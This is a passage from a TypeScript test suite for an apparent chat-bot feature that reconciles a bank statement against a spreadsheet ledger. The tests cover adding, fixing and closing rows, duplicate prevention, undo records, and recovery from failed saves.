    const fake = createFake();
    const token = await openList(fake);
    await tap(fake, `recon:${token}:a:0`);

    assert.deepEqual(fake.added, [
      [
        {
          type: "expense",
          amount: 6.57,
          currency: "SGD",
          category: "Groceries",
          description: "FAIRPRICE XTRA",
          transactionDate: "2026-12-03",
          transactionId: statementRowId(token, 0),
        },
      ],
    ]);
    assert.deepEqual(fake.duplicateChecks, [[statementRowId(token, 0)]]);
    assert.equal(fake.states.get(token)?.state.missing[0].done, true);
    assert.match(fake.answers[0], /Added FAIRPRICE XTRA \$6\.57/);
    assert.equal(fake.edits.length, 1);
    assert.doesNotMatch(fake.edits[0].text, /FAIRPRICE XTRA/);
    assert.match(fake.edits[0].text, /✅ 1 handled\./);
    assert.deepEqual(buttonTexts(fake.edits[0].keyboard), ["➕ 2", "✏️ D1 fix", "➕ D1 add", "Done"]);
    assert.deepEqual(fake.undos, [
      {
        type: "finance_transaction_created",
        description: "FAIRPRICE XTRA ($6.57)",
        data: { transactionId: statementRowId(token, 0) },
      },
    ]);
    assert.deepEqual(fake.completed, ["statement_reconciled", "statement_recon_add"]);
  });

  await test("tapping the same row again adds nothing", async () => {
    const fake = createFake();
    const token = await openList(fake);
    await tap(fake, `recon:${token}:a:0`);
    await tap(fake, `recon:${token}:a:0`);
    assert.equal(fake.added.length, 1);
    assert.equal(fake.answers[1], "Already handled.");
    assert.equal(fake.edits.length, 1);
  });

  await test("a lost tick still cannot add a row twice, because its id is checked first", async () => {
    const fake = createFake();
    const token = await openList(fake);
    fake.switches.dropStateUpdates = true;
    await tap(fake, `recon:${token}:a:0`);
    assert.equal(fake.states.get(token)?.state.missing[0].done, undefined, "the tick was lost");

    await tap(fake, `recon:${token}:a:0`);
    assert.equal(fake.added.length, 1);
    assert.equal(fake.answers[1], "Already in your ledger.");
    assert.equal(fake.undos.length, 1);
  });

  await test("the same statement sent twice cannot add a purchase from both lists", async () => {
    const fake = createFake();
    const first = await openList(fake);
    const second = await openList(fake);
    assert.notEqual(first, second);

    await tap(fake, `recon:${first}:a:0`);
    await tap(fake, `recon:${second}:a:0`);
    assert.equal(fake.added.length, 1, "the second list finds the first list's row");
    assert.match(fake.answers[1], /Not added: your ledger already has "FAIRPRICE XTRA" on 03 Dec/);
    assert.equal(fake.states.get(second)?.state.missing[0].done, true);

    await tap(fake, `recon:${second}:all`);
    assert.deepEqual(
      lastOf(fake.added).map((item) => item.transactionId),
      [statementRowId(second, 1)],
      "the row only the second list still owes is added"
    );
  });

  await test("add these skips a row another list already wrote, and says so", async () => {
    const fake = createFake();
    const first = await openList(fake);
    const second = await openList(fake);
    await tap(fake, `recon:${first}:a:0`);
    await tap(fake, `recon:${second}:all`);
    assert.deepEqual(lastOf(fake.added).map((item) => item.transactionId), [statementRowId(second, 1)]);
    assert.equal(lastOf(fake.answers), "Added 1 row. 1 already in your ledger. /undo within 10 minutes removes them.");
  });

  await test("a purchase logged some other way since the list was made is not added again", async () => {
    const fake = createFake();
    const token = await openList(fake);
    fake.ledger.push(ledgerRow("txn_gmail_9", "2026-12-03", 6.57, "FairPrice"));
    await tap(fake, `recon:${token}:a:0`);
    assert.equal(fake.added.length, 0);
    assert.match(fake.answers[0], /Not added: your ledger already has "FairPrice" on 03 Dec/);
    assert.equal(fake.undos.length, 0);
  });

  await test("an unrelated row with the same amount does not block an add the owner asked for", async () => {
    const fake = createFake();
    const token = await openList(fake);
    fake.ledger.push(ledgerRow("txn_other", "2026-12-03", 6.57, "Laundry"));
    await tap(fake, `recon:${token}:a:0`);
    assert.equal(fake.added.length, 1);
  });

  await test("one new ledger row accounts for only one of two identical statement rows", async () => {
    const statement = statementOf([row("2026-12-03", "BUS FARE", 1.09), row("2026-12-03", "BUS FARE", 1.09)]);
    const fake = createFake({ read: { kind: "statement", statement }, ledger: [] });
    const token = await openList(fake);
    fake.ledger.push(ledgerRow("txn_bus", "2026-12-03", 1.09, "Bus fare"));

    await tap(fake, `recon:${token}:a:0`);
    assert.equal(fake.added.length, 0);
    await tap(fake, `recon:${token}:a:1`);
    assert.equal(fake.added.length, 1, "the second fare is still owed");
  });

  await test("two identical rows on one list are both added when both are missing", async () => {
    const statement = statementOf([row("2026-12-03", "BUS FARE", 1.09), row("2026-12-03", "BUS FARE", 1.09)]);
    const fake = createFake({ read: { kind: "statement", statement }, ledger: [] });
    const token = await openList(fake);
    await tap(fake, `recon:${token}:a:0`);
    await tap(fake, `recon:${token}:a:1`);
    assert.equal(fake.added.length, 2, "this list's own first row must not hide its second");
  });

  await test("copies left by two servers handling one tap are removed and reported", async () => {
    const fake = createFake();
    const token = await openList(fake);
    fake.switches.duplicatesRemoved = 1;
    await tap(fake, `recon:${token}:a:0`);
    assert.deepEqual(fake.duplicateChecks, [[statementRowId(token, 0)]]);
    assert.deepEqual(fake.reports, ["statement.duplicate_rows_removed"]);
  });

  await test("a failed duplicate check is reported without failing the add", async () => {
    const fake = createFake();
    const token = await openList(fake);
    fake.switches.duplicateCheckError = true;
    await tap(fake, `recon:${token}:a:0`);
    assert.equal(fake.added.length, 1);
    assert.equal(fake.states.get(token)?.state.missing[0].done, true);
    assert.deepEqual(fake.reports, ["statement.duplicate_check_failed"]);
  });

  await test("money coming in is added as income", async () => {
    const fake = createFake();
    const token = await openList(fake);
    await tap(fake, `recon:${token}:a:1`);
    assert.equal(fake.added[0][0].type, "income");
    assert.equal(fake.added[0][0].amount, 3000);
    assert.equal(fake.added[0][0].transactionDate, "2026-12-15");
  });

  await test("add these writes every row on screen in one batch with one undo", async () => {
    const fake = createFake();
    const token = await openList(fake);
    await tap(fake, `recon:${token}:all`);

    assert.equal(fake.added.length, 1);
    assert.deepEqual(
      fake.added[0].map((item) => item.transactionId),
      [statementRowId(token, 0), statementRowId(token, 1)]
    );
    assert.equal(fake.answers[0], "Added 2 rows. /undo within 10 minutes removes them.");
    assert.deepEqual(buttonTexts(fake.edits[0].keyboard), ["✏️ D1 fix", "➕ D1 add", "Done"]);
    assert.equal(fake.undos[0].type, "finance_batch_created");
    assert.deepEqual(JSON.parse(fake.undos[0].data.transactionIds), [
      statementRowId(token, 0),
      statementRowId(token, 1),
    ]);
  });

  await test("add these skips rows already handled and says so when none are left", async () => {
    const fake = createFake();
    const token = await openList(fake);
    await tap(fake, `recon:${token}:a:0`);
    await tap(fake, `recon:${token}:all`);
    assert.deepEqual(fake.added[1].map((item) => item.transactionId), [statementRowId(token, 1)]);
    assert.equal(fake.undos[1].type, "finance_transaction_created");

    await tap(fake, `recon:${token}:all`);
    assert.equal(fake.added.length, 2);
    assert.equal(fake.answers[2], "Nothing left to add.");
  });

  await test("fixing an amount sets the ledger row to the statement's, guarded by its old value", async () => {
    const fake = createFake();
    const token = await openList(fake);
    await tap(fake, `recon:${token}:f:0`);

    assert.deepEqual(fake.fixes, [
      {
        transactionId: "txn_b",
        expected: { amount: 12.4, currency: "SGD" },
        next: { amount: 14.2, currency: "SGD" },
      },
    ]);
    assert.doesNotMatch(fake.edits[0].text, /GRAB\*RIDE/);
    assert.deepEqual(buttonTexts(fake.edits[0].keyboard), ["➕ 1", "➕ 2", "➕ Add these 2", "Done"]);
    assert.equal(fake.undos[0].type, "finance_transaction_updated");
    assert.equal(fake.undos[0].data.transactionId, "txn_b");
    assert.deepEqual(JSON.parse(fake.undos[0].data.previous), { amount: 12.4, currency: "SGD" });
    assert.equal(fake.added.length, 0);

    await tap(fake, `recon:${token}:f:0`);
    assert.equal(fake.fixes.length, 1);
    assert.equal(fake.answers[1], "Already handled.");
  });

  await test("a different amount can be added as its own purchase, leaving the ledger row alone", async () => {
    const fake = createFake();
    const token = await openList(fake);
    await tap(fake, `recon:${token}:n:0`);

    assert.deepEqual(fake.added, [
      [
        {
          type: "expense",
          amount: 14.2,
          currency: "SGD",
          category: "Transport",
          description: "GRAB*RIDE",
          transactionDate: "2026-12-05",
          transactionId: statementRowId(token, "m0"),
        },
      ],
    ]);
    assert.equal(fake.fixes.length, 0);
    assert.equal(fake.states.get(token)?.state.mismatched[0].done, true);
    assert.deepEqual(buttonTexts(fake.edits[0].keyboard), ["➕ 1", "➕ 2", "➕ Add these 2", "Done"]);

    await tap(fake, `recon:${token}:f:0`);
    assert.equal(fake.fixes.length, 0, "a row added as new can no longer be fixed");
  });

  await test("fixing a row that has gone from the ledger changes nothing", async () => {
    const fake = createFake();
    const token = await openList(fake);
    fake.switches.fixOutcome = "gone";
    await tap(fake, `recon:${token}:f:0`);
    assert.match(fake.answers[0], /couldn't find that ledger row/);
    assert.equal(fake.states.get(token)?.state.mismatched[0].done, undefined);
    assert.equal(fake.edits.length, 0);
    assert.equal(fake.undos.length, 0);
  });

  await test("fixing a row that was edited since the list was made leaves it alone", async () => {
    const fake = createFake();
    const token = await openList(fake);
    fake.switches.fixOutcome = "changed";
    await tap(fake, `recon:${token}:f:0`);
    assert.match(fake.answers[0], /has changed since this list was made/);
    assert.equal(fake.states.get(token)?.state.mismatched[0].done, undefined);
    assert.equal(fake.undos.length, 0);
  });

  await test("the keyboard goes away once every row is handled", async () => {
    const fake = createFake();
    const token = await openList(fake);
    await tap(fake, `recon:${token}:all`);
    await tap(fake, `recon:${token}:f:0`);
    assert.equal(fake.edits[1].keyboard, undefined);
    assert.doesNotMatch(fake.edits[1].text, /➕ adds a row/);
    assert.match(fake.edits[1].text, /✅ 2 handled\./);
  });

  await test("done closes the list and removes the buttons without touching the ledger", async () => {
    const fake = createFake();
    const token = await openList(fake);
    await tap(fake, `recon:${token}:x`);
    assert.equal(fake.states.get(token)?.state.closed, true);
    assert.equal(fake.edits[0].keyboard, undefined);
    assert.equal(fake.added.length, 0);
    assert.deepEqual(fake.completed, ["statement_reconciled", "statement_recon_close"]);
  });

  await test("an unknown or expired list removes its buttons and adds nothing", async () => {
    const fake = createFake();
    await openList(fake);
    await tap(fake, "recon:ffffffffffffffff:a:0");
    assert.match(fake.answers[0], /expired/);
    assert.deepEqual(fake.removedKeyboards, [9]);
    assert.equal(fake.added.length, 0);
  });

  await test("another user's tap on a list is treated as expired", async () => {
    const fake = createFake();
    const token = await openList(fake);
    await tap(fake, `recon:${token}:all`, 999);
    assert.match(fake.answers[0], /expired/);
    assert.equal(fake.added.length, 0);
  });

  await test("malformed button data is answered and ignored", async () => {
    const fake = createFake();
    await openList(fake);
    await tap(fake, "recon:nonsense");
    assert.equal(fake.answers[0], "Unknown or expired action.");
    assert.equal(fake.calls.existingIds, 0);
    assert.equal(fake.added.length, 0);
  });

  await test("a row index past the end of the list is refused", async () => {
    const fake = createFake();
    const token = await openList(fake);
    await tap(fake, `recon:${token}:a:7`);
    await tap(fake, `recon:${token}:f:7`);
    await tap(fake, `recon:${token}:n:7`);
    assert.deepEqual(fake.answers, Array(3).fill("That row is no longer on the list."));
    assert.equal(fake.added.length, 0);
    assert.equal(fake.fixes.length, 0);
  });

  await test("when the ledger cannot be checked nothing is added, and a later tap works", async () => {
    const fake = createFake();
    const token = await openList(fake);

    fake.switches.existingIdsError = true;
    await assert.rejects(() => tap(fake, `recon:${token}:a:0`), /Sheets is down/);
    fake.switches.existingIdsError = false;

    fake.switches.ledgerError = true;
    await assert.rejects(() => tap(fake, `recon:${token}:a:0`), /Sheets is down/);
    fake.switches.ledgerError = false;

    assert.equal(fake.added.length, 0);
    assert.deepEqual(fake.answers, Array(2).fill("Something went wrong. It is safe to tap again."));
    assert.equal(fake.states.get(token)?.state.missing[0].done, undefined);

    await tap(fake, `recon:${token}:a:0`);
    assert.equal(fake.added.length, 1);
  });

  await test("a description with no name words is still not added from two lists", async () => {
    const statement = statementOf([
      row("2026-12-03", "PAYNOW TRANSFER", 50),
      row("2026-12-04", "NETS", 12),
      row("2026-12-05", "H&M", 39.9),
      row("2026-12-06", "7-11", 3.2),
    ]);
    const fake = createFake({ read: { kind: "statement", statement }, ledger: [] });
    const first = await openList(fake);
    const second = await openList(fake);

    await tap(fake, `recon:${first}:all`);
    assert.equal(fake.added[0].length, 4);

    await tap(fake, `recon:${second}:a:1`);
    assert.match(lastOf(fake.answers), /Not added: your ledger already has "NETS" on 04 Dec/);
    await tap(fake, `recon:${second}:all`);
    assert.equal(lastOf(fake.answers), "Nothing added: these were already in your ledger.");
    assert.equal(fake.added.length, 1, "nothing from the second list reaches the ledger");
    assert.equal(fake.ledger.length, 4);
  });

  await test("after a fix whose list save failed, the purchase cannot be added again", async () => {
    const fake = createFake();
    const token = await openList(fake);

    fake.switches.failStateUpdates = true;
    await assert.rejects(() => tap(fake, `recon:${token}:f:0`), /Sheets is down/);
    fake.switches.failStateUpdates = false;
    assert.equal(fake.fixes.length, 1, "the ledger row was changed before the save failed");
    assert.equal(fake.undos.length, 1, "the undo was saved before the list");
    assert.equal(fake.states.get(token)?.state.mismatched[0].done, undefined);

    await tap(fake, `recon:${token}:n:0`);
    assert.equal(fake.added.length, 0);
    assert.match(lastOf(fake.answers), /Not added: your ledger already has "Grab ride" on 05 Dec/);
    assert.equal(fake.states.get(token)?.state.mismatched[0].done, true);
  });

  await test("tapping fix again after a failed list save finishes the job without a second write", async () => {
    const fake = createFake();
    const token = await openList(fake);

    fake.switches.failStateUpdates = true;
    await assert.rejects(() => tap(fake, `recon:${token}:f:0`), /Sheets is down/);
    fake.switches.failStateUpdates = false;

    await tap(fake, `recon:${token}:f:0`);
    assert.equal(fake.fixes.length, 1);
    assert.match(lastOf(fake.answers), /already shows \$14\.20\. \/undo within 10 minutes puts back \$12\.40/);
    assert.equal(fake.states.get(token)?.state.mismatched[0].done, true);
    assert.deepEqual(JSON.parse(lastOf(fake.undos).data.previous), { amount: 12.4, currency: "SGD" });
  });

  await test("a ledger row corrected some other way is not added again as its own purchase", async () => {
    const fake = createFake();
    const token = await openList(fake);
    const paired = fake.ledger.find((item) => item.transactionId === "txn_b");
    assert.ok(paired);
    paired.amount = 14.2;

    await tap(fake, `recon:${token}:n:0`);
    assert.equal(fake.added.length, 0);
    assert.match(lastOf(fake.answers), /Not added: your ledger already has "Grab ride"/);
  });

  await test("a row added as its own purchase is not also fixed when its tick was lost", async () => {
    const fake = createFake();
    const token = await openList(fake);

    fake.switches.failStateUpdates = true;
    await assert.rejects(() => tap(fake, `recon:${token}:n:0`), /Sheets is down/);
    fake.switches.failStateUpdates = false;
    assert.equal(fake.added.length, 1);
    assert.equal(fake.undos.length, 1, "the undo was saved before the list");

    await tap(fake, `recon:${token}:f:0`);
    assert.equal(fake.fixes.length, 0);
    assert.match(lastOf(fake.answers), /already added as its own purchase/);
    assert.equal(fake.ledger.find((item) => item.transactionId === "txn_b")?.amount, 12.4);
    assert.equal(fake.states.get(token)?.state.mismatched[0].done, true);
  });

  await test("fix writes only when the ledger row still holds what the list showed", () => {
    const expected = { amount: 12.4, currency: "SGD" };
    const next = { amount: 14.2, currency: "SGD" };
    const held = (amount: string, currency = "SGD", status = "active") => ({ amount, currency, status });

    assert.equal(decideFix(null, expected, next), "gone");
    assert.equal(decideFix(held("12.40", "SGD", "deleted"), expected, next), "gone");
    assert.equal(decideFix(held("12.40"), expected, next), "write");
    assert.equal(decideFix(held("S$12.40", ""), expected, next), "write");
    assert.equal(decideFix(held("14.2"), expected, next), "already");
    assert.equal(decideFix(held("13.00"), expected, next), "changed");
    assert.equal(decideFix(held("12.40", "USD"), expected, next), "changed");
    assert.equal(decideFix(held("abc"), expected, next), "changed");
  });

  await test("ledger rows are located by tab and sheet row, whatever their status", () => {
    const located = collectTransactionRowRefs(
      ["txn_1", "txn_2", "txn_9"],
      [
        {
          sheetName: "Dec 2026",
          rows: [
            ["txn_0", "", "", "", "", "", "", "active"],
            ["txn_1", "", "", "", "", "", "", ""],
            [],
            ["txn_1", "", "", "", "", "", "", "Deleted"],
          ],
        },
        { sheetName: "Jan 2027", rows: [[" txn_2 "], ["txn_1", "", "", "", "", "", "", "active"]] },
      ]
    );
    assert.deepEqual([...located.keys()], ["txn_1", "txn_2"]);
    assert.deepEqual(located.get("txn_1"), [
      { sheetName: "Dec 2026", rowNumber: 3, status: "active" },
      { sheetName: "Dec 2026", rowNumber: 5, status: "deleted" },
      { sheetName: "Jan 2027", rowNumber: 3, status: "active" },
    ]);
    assert.deepEqual(located.get("txn_2"), [{ sheetName: "Jan 2027", rowNumber: 2, status: "active" }]);
    assert.equal(collectTransactionRowRefs([""], [{ sheetName: "Dec 2026", rows: [[], [""]] }]).size, 0);
  });

  await test("duplicate cleanup keeps the first active copy and never the only one", () => {
    const ref = (rowNumber: number, status: string) => ({ sheetName: "Dec 2026", rowNumber, status });
    const extras = extraActiveCopies(
      new Map([
        ["txn_once", [ref(2, "active")]],
        ["txn_twice", [ref(3, "active"), ref(4, "active")]],
        ["txn_undone", [ref(5, "deleted"), ref(6, "active")]],
        ["txn_thrice", [ref(7, "deleted"), ref(8, "active"), ref(9, "active"), ref(10, "active")]],
      ])
    );
    assert.deepEqual(extras.map((item) => item.rowNumber), [4, 9, 10]);
  });

  await test("an empty sheet row is not counted as a ledger row that cannot be read", () => {
    assert.equal(isBlankLedgerRow({ transactionId: "", timestamp: "", amount: "" }), true);
    assert.equal(isBlankLedgerRow({ transactionId: "txn_1", timestamp: "", amount: "" }), false);
    assert.equal(isBlankLedgerRow({ transactionId: "", timestamp: "", amount: "5.50" }), false);
  });

  await test("a second tap while the first is still running is turned away", async () => {
    const fake = createFake();
    const token = await openList(fake);
    let release: () => void = () => {};
    fake.switches.holdExistingIds = new Promise<void>((resolve) => {
      release = resolve;
    });

    const first = tap(fake, `recon:${token}:a:0`);
    await new Promise((resolve) => setTimeout(resolve, 5));
    await tap(fake, `recon:${token}:a:0`);
    assert.match(fake.answers[0], /Still working on your last tap/);

    release();
    await first;
    assert.equal(fake.added.length, 1);
  });

  await test("a failed message edit or undo save does not undo the ledger change", async () => {
    const fake = createFake();
    const token = await openList(fake);
    fake.switches.editError = true;
    fake.switches.undoError = true;
    await tap(fake, `recon:${token}:a:0`);

    assert.equal(fake.added.length, 1);
    assert.equal(fake.states.get(token)?.state.missing[0].done, true);
    assert.deepEqual(fake.reports, ["statement.undo_register_failed", "statement.message_edit_failed"]);
    assert.deepEqual(fake.completed, ["statement_reconciled", "statement_recon_add"]);
  });

  console.log(`\n  ${passed} passed, ${failed} failed\n`);
  if (failed > 0) process.exit(1);
}

main().catch((error) => {
  console.error(error);
  process.exit(1);
});
